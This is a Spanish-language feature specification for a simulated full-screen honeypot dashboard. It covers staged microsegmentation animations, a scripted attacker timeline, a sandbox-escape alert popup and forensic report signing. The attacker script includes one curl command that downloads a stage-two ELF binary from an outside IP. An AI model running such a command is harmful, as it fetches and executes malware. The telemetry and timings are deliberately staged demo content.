# Especificación Técnica: Dashboard Táctico de Honeypot a Pantalla Completa, Telemetría de Ciberseguridad y Auditoría Forense

## 1. Visión General
Esta funcionalidad transforma la respuesta a incidentes Zero-Day en una experiencia táctica de nivel militar. Sustituye paneles apretados por un **Dashboard Táctico Dedicado a Pantalla Completa** (con opción de apertura en pestaña/ventana independiente para doble monitor). Incorpora telemetría de ciberseguridad formal (gráficas de tráfico de paquetes con ECharts, tabla de syscalls interceptadas en kernel, control de cuotas cgroup v2), latencias técnicas realistas (6-8s) y una paleta visual austera sin emoticonos inspirada en Google Chronicle y Mandiant.

---

## 2. Flujo Operativo Completo

```
[Paso 1: Captura IoC]
        │
        ▼
[Paso 2: Microsegmentación Progresiva] ──► (~7 segundos de latencia realista con streaming eBPF)
        │
        ▼
[Paso 3: Despliegue de Señuelo]
        │
        ▼
[DASHBOARD TÁCTICO DE HONEYPOT A PANTALLA COMPLETA]
   ├── Cabecera de Activo Señuelo (FQDN, URL, Socket Ingress WAN <-> DMZ Cowrie-01)
   ├── Gráfica ECharts en Tiempo Real: Rendimiento de Paquetes Ingress/Egress y Ancho de Banda
   ├── Matriz de Syscalls Interceptadas (ptrace, sys_bpf, execve, cgroup memory 512MB)
   ├── Consola de Tráfico Crudo de Socket en Directo
   ├── Sargentin Copilot: Explicación con terminología avanzada de ciberseguridad
   ├── [POP-UP CRÍTICO]: Alerta de Evasión de Sandbox (CVE Kernel Escape)
   ├── Expediente Forense en Streaming (Generándose línea por línea)
   └── Panel de Dictamen y Firma de Operador Integrado (Paso 4)
        │
        ▼
[Página Principal: Mapa Global]
   └── Clic en Incidencia Resuelta ──► Expediente Forense INMUTABLE (Solo Lectura)
```

---

## 3. Especificación Detallada de Componentes

### 3.1. Microsegmentación Progresiva (Paso 2)
* **Comportamiento**: Al invocar `/aislar_host` o hacer clic en "Aplicar DROP":
  * No pasa instantáneamente al Paso 3.
  * Inicia un estado `isIsolating: true` durante ~3.5 segundos.
  * Muestra una animación de inyección de reglas de kernel:
    1. *Compilando hook XDP eBPF para interfaz ingress...*
    2. *Inyectando regla de corte en tabla raw de iptables...*
    3. *Verificando caída de paquetes TCP SYN...*
  * El log de kernel inferior muestra el streaming en directo con timestamp UTC.
  * Al finalizar, muta el estado a Paso 3 y notifica en el chat de Sargentin.

### 3.2. Honeypot War Room en Pantalla Dividida (Paso 3)
* **Diseño Split-Screen**:
  * Panel izquierdo: Topología de red destacando el nodo señuelo `Cowrie-DMZ-01` conectado al atacante con halo cian pulsante.
  * Panel derecho: **Honeypot Sandbox Monitor**:
    * **Simulación del Atacante (Cadencia de 10 segundos)**:
      * *Segundo 0*: Atacante conecta por puerto señuelo y sondea credenciales.
      * *Segundo 10*: Atacante solicita descarga de binario etapa 2 (`curl -s http://194.26.../stage2.elf`). Se captura hash SHA-256.
      * *Segundo 20*: **Evento Anómalo Crítico (Evasión de Sandbox)**: Intento de explotación de kernel cgroup para escapar del contenedor señuelo.
        * **POP-UP MODAL DE ALERTA ROJA TÁCTICA**:
          * Sirena visual y sonido/vibración táctica.
          * Sargentin alerta: *"¡ALERTA CRÍTICA: Intento de escape de sandbox detectado! Autorice congelación del proceso `ptrace`."*
          * Botón: `[AUTORIZAR CONTENCIÓN INMEDIATA]`. Al pulsar, la evasión se frustra y se aísla el payload.
      * *Segundo 30*: Neutralización completa y recolección final de artefactos.
    * **Sargentin Copilot**:
      * Presente con su visor dinámico explicando cada fase del adversario y registrando hallazgos.
    * **Informe de Inteligencia en Vivo (Editable)**:
      * Área inferior sincronizada en tiempo real con los IoCs capturados, Tácticas MITRE y notas.
      * Textarea con tipografía monospace donde el analista puede modificar las conclusiones.
      * Botones:
        * `[DESCARGAR INFORME (.MD)]`: Descarga instantánea de archivo `informe-forense-[INC-ID].md`.
        * `[CONCLUIR CUARENTENA]`: Cierra la pantalla dividida, actualiza el estado y regresa al panel principal del incidente con el Paso 4 listo.

### 3.3. Auditoría y Firma de Dictamen (Paso 4)
* Al hacer clic en "Firmar y Resolver (/auditar)":
  * Se abre una vista modal táctica a pantalla completa de **Auditoría Forense GSEC**:
    * Resumen completo del Honeypot (duración, intentos de evasión frustrados, IoCs).
    * Reglas activas (`iptables`, `ebpf`).
    * Nombre del analista autenticado (`currentUser`).
    * Timestamp UTC oficial y hash de integridad del dictamen.
    * Botón de acción: `[FIRMAR Y ARCHIVAR EN REGISTRO DUCKDB]`.
  * Al confirmar:
    * Se archiva el incidente en `resolvedIncidents` con el informe completo adjunto.
    * Redirige al analista a la **Página Principal del Mapa (Vista Global)**.

### 3.4. Vista de Incidencia Resuelta (Solo Lectura)
* Desde el mapa global o el feed lateral, al hacer clic en una incidencia con estado `CONTAINED`:
  * Se abre una pantalla modal/panel de **Expediente Forense Inmutable**:
    * Muestra todas las fases ejecutadas (Paso 1 a 4).
    * Visualización completa del informe del Honeypot y del dictamen firmado por el operador.
    * **Modo estrictamente informativo y de solo lectura**: sin botones de acción, inputs deshabilitados, con sello visual *"CASO CERRADO // REGISTRO INMUTABLE"*.

---

## 4. Estado Global Zustand (`useTacticalStore`)
* Nuevas propiedades en `TacticalState`:
  * `isIsolatingHost: Record<string, boolean>`
  * `honeypotSession: Record<string, HoneypotSessionState>`
  * `fullIncidentReports: Record<string, FullForensicDossier>`
  * Acciones:
    * `startMicrosegmentation(incidentId)`
    * `updateHoneypotEvent(incidentId, event)`
    * `saveAnalystDraftReport(incidentId, reportContent)`
    * `finalizeQuarantine(incidentId)`
    * `signAndArchiveIncident(incidentId, finalDossier)`
